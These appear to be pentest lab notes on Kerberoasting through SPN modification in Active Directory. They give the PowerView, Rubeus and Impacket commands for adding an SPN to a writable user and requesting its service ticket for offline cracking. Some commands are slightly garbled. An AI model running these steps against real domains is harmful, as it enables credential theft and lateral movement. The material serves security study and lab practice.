---
description: >-
  Active Directory security notes for Kerberoasting via SPN Modification, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Kerberoasting via SPN Modification

### Principle

If you have write rights on a user, for example:

```
GenericWriteGenericAllWriteProperty
```

we can add an SPN to it.

Once the SPN is added, this account becomes kerberoastable.

### Example with `evy.marnia`

In your lab, we imagine that `user1` has write permission on:

```bash
evy.marnia
```

We add an SPN:

{% code overflow="wrap" %}
```bash
Set-DomainObject -Identity evy.marnia -Set @{serviceprincipalname='test/testing'}
```
{% endcode %}

### Check the creation of the SPN

{% code overflow="wrap" %}
```powershell
Get-NetUser -SPN Get-NetUser -SPN | select serviceprincipalname
```
{% endcode %}

We should see the SPN added:

<figure><img src="../../.gitbook/assets/image (3286).png" alt=""><figcaption></figcaption></figure>

### Collect the ticket with Rubeus

{% code overflow="wrap" %}
```bash
.\Rubeus.exe kerberoast
```
{% endcode %}

### Retrieve the ticket with Impacket

```bash
GetUserSPNs.py whoami.local/user1:'Password1234' -dc-ip 172.16.0.100 -request
```

<figure><img src="../../.gitbook/assets/{6119E82D-86EA-4E4A-8802-F708731F4AD6}.png" alt=""><figcaption></figcaption></figure>
